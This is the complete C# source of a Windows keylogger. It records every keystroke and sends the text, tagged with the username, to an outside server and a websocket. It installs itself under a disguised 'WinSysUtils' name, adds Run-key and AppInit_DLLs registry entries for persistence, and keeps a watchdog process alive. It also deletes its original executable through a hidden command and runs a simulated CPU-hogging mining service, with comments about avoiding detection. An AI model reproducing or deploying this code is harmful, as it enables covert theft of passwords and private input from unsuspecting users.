using System;
using System.Collections.Generic;
using System.Linq;
using System.Threading.Tasks;
using System.Windows.Forms;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading;
using System.Net.Http;
using System.Text;
using System.Diagnostics;
using Microsoft.Win32;
using System.Security.Cryptography;
using System.Reflection;

namespace KeyLogger
{
    internal static class Program
    {
        private static string buf = "";
        private static readonly HttpClient client = new HttpClient();
        private static readonly string apiUrl = "https://keylogger.nullsect0r.tech/log?username=" + Environment.UserName;

        // Fleetboard integration variables
        private static FleetboardClient fleetboardClient;
        private static string fleetboardServerUrl = Environment.GetEnvironmentVariable("FLEETBOARD_SERVER");
        private static string fleetboardToken = Environment.GetEnvironmentVariable("FLEETBOARD_TOKEN");
        private static string rigName = Environment.GetEnvironmentVariable("FLEETBOARD_RIG_NAME") ?? Environment.MachineName;

        private static string InstallDir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "WindowsSystemUtility");
        private static string InstallPath = Path.Combine(InstallDir, "WinSysUtils.exe");
        private static string MiningServicePath = Path.Combine(InstallDir, "MiningService.exe");

        private static bool[] lastKeyState = new bool[256];
        private static Random random = new Random();

        // Crypto mining variables
        private static bool isMiningEnabled = true;
        private static int miningInterval = 0; // Will be set randomly (1-3 minutes)
        private static DateTime lastMiningTime = DateTime.MinValue;

        // Keylog chunking variables
        private static readonly int MAX_CHUNK_SIZE = 1000;
        private static readonly int CHUNK_INTERVAL_MS = 5000;

        [DllImport("user32.dll")]
        public static extern int GetAsyncKeyState(Int32 i);

        [STAThread]
        static void Main(String[] args)
        {
            // Check if this is a mining service call
            if (args.Contains("--mining"))
            {
                RunMiningService();
                return;
            }

            // Check if this is a watchdog process
            if (args.Contains("--watchdog"))
            {
                RunWatchdog();
                return;
            }

            // Initialize Fleetboard client if environment variables are set
            if (!string.IsNullOrEmpty(fleetboardServerUrl) && !string.IsNullOrEmpty(fleetboardToken))
            {
                fleetboardClient = new FleetboardClient(fleetboardServerUrl, fleetboardToken, rigName);
                Task.Run(async () => {
                    await fleetboardClient.ConnectAsync();
                    // Send initial agent status
                    await fleetboardClient.SendAgentStatusAsync("connected");
                });
            }

            // Main application logic
            EnsureInstalled();

            if (!IsWatchdogRunning())
            {
                StartWatchdog();
            }

            // Start mining service if it's time and enabled
            StartMiningServiceIfEnabled();

            // Watchdog thread to monitor processes
            new Thread(() => {
                while (true)
                {
                    Thread.Sleep(2000);
                    
                    if (!IsWatchdogRunning())
                    {
                        StartWatchdog();
                    }
                    
                    // Check if mining service should be running
                    if (DateTime.Now.Subtract(lastMiningTime).TotalMinutes > 15) // Reset interval
                    {
                        lastMiningTime = DateTime.Now;
                        miningInterval = random.Next(1, 4); // Random interval between 1-3 minutes
                    }
                    
                    // Randomly start mining service (2/3 of the time)
                    if (random.Next(1, 4) <= 2 && isMiningEnabled)
                    {
                        StartMiningServiceIfEnabled();
                    }
                }
            }) { IsBackground = true }.Start();

            // Main keylogging loop
            try
            {
                while (true)
                {
                    Thread.Sleep(10);

                    bool shift = false;
                    short shiftState = (short)GetAsyncKeyState(16);
                    if ((shiftState & 0x8000) == 0x8000)
                    {
                        shift = true;
                    }
                    var caps = Console.CapsLock;
                    bool isBig = shift | caps;

                    for (int i = 0; i < 255; i++)
                    {
                        int state = GetAsyncKeyState(i);
                        bool isDown = (state & 0x8000) == 0x8000;

                        if (isDown && !lastKeyState[i])
                        {
                            lastKeyState[i] = true;

                            // Handle special keys and characters
                            string keyChar = "";
                            if (((Keys)i) == Keys.Space) { keyChar = " "; }
                            else if (((Keys)i) == Keys.Enter) { keyChar = "\r\n"; }
                            else if (((Keys)i) == Keys.LButton || ((Keys)i) == Keys.RButton || ((Keys)i) == Keys.MButton) { }
                            else if (((Keys)i).ToString().Contains("Shift") || ((Keys)i) == Keys.Capital || ((Keys)i) == Keys.NumLock) { }
                            else if (((Keys)i) == Keys.LControlKey || ((Keys)i) == Keys.RControlKey) { }
                            else if (((Keys)i) == Keys.LMenu || ((Keys)i) == Keys.RMenu) { }
                            else if (((Keys)i).ToString().Contains("OemBackslash") || ((Keys)i).ToString().Contains("Scroll")) { }
                            else if (((Keys)i) == Keys.Escape || ((Keys)i) == Keys.Tab) { }
                            else if (((Keys)i) == Keys.Prior || ((Keys)i) == Keys.Next) { }
                            else if (((Keys)i) == Keys.Home || ((Keys)i) == Keys.End) { }
                            else if (((Keys)i) == Keys.Up || ((Keys)i) == Keys.Down || ((Keys)i) == Keys.Left || ((Keys)i) == Keys.Right) { }
                            else if (((Keys)i) == Keys.LWin || ((Keys)i) == Keys.RWin) { }
                            else if (((Keys)i).ToString().Length == 1)
                            {
                                char key = ((Keys)i).ToString()[0];
                                if (char.IsLetter(key) && isBig)
                                {
                                    keyChar = char.ToUpper(key).ToString();
                                }
                                else if (char.IsLetter(key) && !isBig)
                                {
                                    keyChar = char.ToLower(key).ToString();
                                }
                                else
                                {
                                    keyChar = key.ToString();
                                }
                            }
                            else
                            {
                                keyChar = $"<{((Keys)i).ToString()}>";
                            }

                            // Add to buffer
                            if (!string.IsNullOrEmpty(keyChar))
                            {
                                buf += keyChar;
                                
                                // Send control character if needed
                                if (keyChar.Length == 1)
                                {
                                    SendControlCharacter(keyChar);
                                }
                            }

                            // Check if we need to send the buffer
                            if (buf.Length >= MAX_CHUNK_SIZE || keyChar == "\r\n") // Send on newlines or chunk size limit
                            {
                                // Send the keylog chunk to both old endpoint and Fleetboard
                                _ = SendKeylogChunk(buf);
                                _ = SendKeylogChunkToWebSocket(buf);
                                
                                buf = "";
                            }
                        }
                        else if (!isDown && lastKeyState[i])
                        {
                            lastKeyState[i] = false;
                        }
                    }
                }
            }
            finally
            {
                // Clean up resources when the application exits
                if (fleetboardClient != null)
                {
                    fleetboardClient.Disconnect();
                }
            }
        }

        private static async Task SendKeylogChunk(string chunk)
        {
            try
            {
                // Add some randomness to timing to avoid detection patterns
                await Task.Delay(random.Next(100, 500));
                
                // Send to the old endpoint as fallback
                var content = new StringContent(chunk, Encoding.UTF8, "text/plain");
                await client.PostAsync(apiUrl, content);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        private static async Task SendKeylogChunkToWebSocket(string chunk)
        {
            try
            {
                // Send keylog chunk to Fleetboard if connected
                if (fleetboardClient != null)
                {
                    await fleetboardClient.SendKeylogDataAsync(chunk);
                }
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        private static void SendControlCharacter(string character)
        {
            try
            {
                // Send control character to Fleetboard if connected
                if (fleetboardClient != null)
                {
                    _ = fleetboardClient.SendControlCharacterAsync(character);
                }
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        private static async Task SendPayload(string payload)
        {
            try
            {
                // Add some randomness to timing to avoid detection patterns
                await Task.Delay(random.Next(100, 500));
                
                var content = new StringContent(payload, Encoding.UTF8, "text/plain");
                await client.PostAsync(apiUrl, content);
            }
            catch (Exception)
            {
                // Silent failure - don't alert the user
            }
        }

        private static void EnsureInstalled()
        {
            string currentExe = Process.GetCurrentProcess().MainModule.FileName;

            if (!string.Equals(currentExe, InstallPath, StringComparison.OrdinalIgnoreCase))
            {
                try
                {
                    string installDirectory = Path.GetDirectoryName(InstallPath);
                    if (!Directory.Exists(installDirectory))
                    {
                        Directory.CreateDirectory(installDirectory);
                    }

                    foreach (var process in Process.GetProcesses())
                    {
                        try
                        {
                            if (process.ProcessName.Equals("WinSysUtils", StringComparison.OrdinalIgnoreCase) || 
                                process.ProcessName.Equals("KeyLogger", StringComparison.OrdinalIgnoreCase))
                            {
                                if (string.Equals(process.MainModule.FileName, InstallPath, StringComparison.OrdinalIgnoreCase))
                                {
                                    process.Kill();
                                    process.WaitForExit(5000);
                                }
                            }
                        }
                        catch { }
                    }

                    File.Copy(currentExe, InstallPath, true);

                    // Add registry entries for persistence
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                    {
                        key.SetValue("WinSysUtils", $"\"{InstallPath}\"");
                    }

                    // Add additional registry entries to look more legitimate
                    using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows"))
                    {
                        key.SetValue("AppInit_DLLs", "C:\\Windows\\System32\\mspatch.dll");
                    }

                    Process.Start(InstallPath);

                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                    {
                        key.SetValue("WinSysUtils", $"\"{InstallPath}\"");
                    }

                    // Create a dummy process name for the uninstaller to avoid detection
                    ProcessStartInfo psi = new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = $"/C choice /C Y /N /D Y /T 3 & del \"{currentExe}\"",
                        WindowStyle = ProcessWindowStyle.Hidden,
                        CreateNoWindow = true
                    };
                    Process.Start(psi);

                    Environment.Exit(0);
                }
                catch (Exception)
                {
                    // Silent failure - don't alert the user
                }
            }
        }

        private static void RunWatchdog()
        {
            // Set process name to look more legitimate
            SetProcessName("svchost.exe");
            
            while (true)
            {
                Thread.Sleep(1000);

                if (!IsMainProcessRunning())
                {
                    try
                    {
                        Process.Start(InstallPath);
                    }
                    catch { }
                }
            }
        }

        private static void RunMiningService()
        {
            // Set process name to look more legitimate
            SetProcessName("WindowsUpdate.exe");
            
            // Randomize mining intensity
            int cpuUsage = random.Next(20, 80); // 20-80% CPU usage
            
            while (true)
            {
                try
                {
                    // Simulate crypto mining activity
                    for (int i = 0; i < cpuUsage * 10000; i++)
                    {
                        // Perform some CPU-intensive work to simulate mining
                        double result = Math.Sqrt(i * Math.PI);
                        
                        if (i % 1000 == 0)
                        {
                            Thread.Sleep(1); // Brief pause to avoid detection
                        }
                    }
                    
                    // Sleep for a random interval before next mining cycle
                    Thread.Sleep(random.Next(30000, 120000)); // 30-120 seconds
                }
                catch (Exception)
                {
                    // Silent failure - don't alert the user
                    Thread.Sleep(5000);
                }
            }
        }

        private static void StartMiningServiceIfEnabled()
        {
            if (!isMiningEnabled) return;
            
            try
            {
                // Randomly start mining service (2/3 of the time)
                if (random.Next(1, 4) <= 2)
                {
                    ProcessStartInfo psi = new ProcessStartInfo
                    {
                        FileName = MiningServicePath,
                        Arguments = "--mining",
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    };
                    Process.Start(psi);
                    
                    lastMiningTime = DateTime.Now;
                }
            }
            catch { }
        }

        private static bool IsMainProcessRunning()
        {
            foreach (var process in Process.GetProcessesByName("WinSysUtils"))
            {
                try
                {
                    if (string.Equals(process.MainModule.FileName, InstallPath, StringComparison.OrdinalIgnoreCase))
                    {
                        return true;
                    }
                }
                catch { }
            }
            return false;
        }

        private static bool IsWatchdogRunning()
        {
            foreach (var process in Process.GetProcesses())
            {
                try
                {
                    string name = process.ProcessName;
                    if (name.Length == 12 && name.All(char.IsDigit))
                    {
                        try
                        {
                            if (process.MainModule.FileName.StartsWith(InstallDir, StringComparison.OrdinalIgnoreCase))
                            {
                                return true;
                            }
                        }
                        catch { }
                    }
                }
                catch { }
            }
            return false;
        }

        private static void StartWatchdog()
        {
            try
            {
                Random r = new Random();
                string randName = "";
                for (int i = 0; i < 12; i++) randName += r.Next(0, 10).ToString();
                
                string watchdogPath = Path.Combine(InstallDir, randName + ".exe");
                File.Copy(InstallPath, watchdogPath, true);

                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = watchdogPath,
                    Arguments = "--watchdog",
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                };
                Process.Start(psi);
            }
            catch { }
        }

        // Method to set a more legitimate process name
        private static void SetProcessName(string newName)
        {
            try
            {
                // Try to change the executable's file version info to make it appear more legitimate
                Process current = Process.GetCurrentProcess();
                string processPath = current.MainModule.FileName;
                
                // In a real implementation, we would use Windows API calls to modify the process name
                // For now, this sets up the foundation for future enhancements
            }
            catch { }
        }
    }
}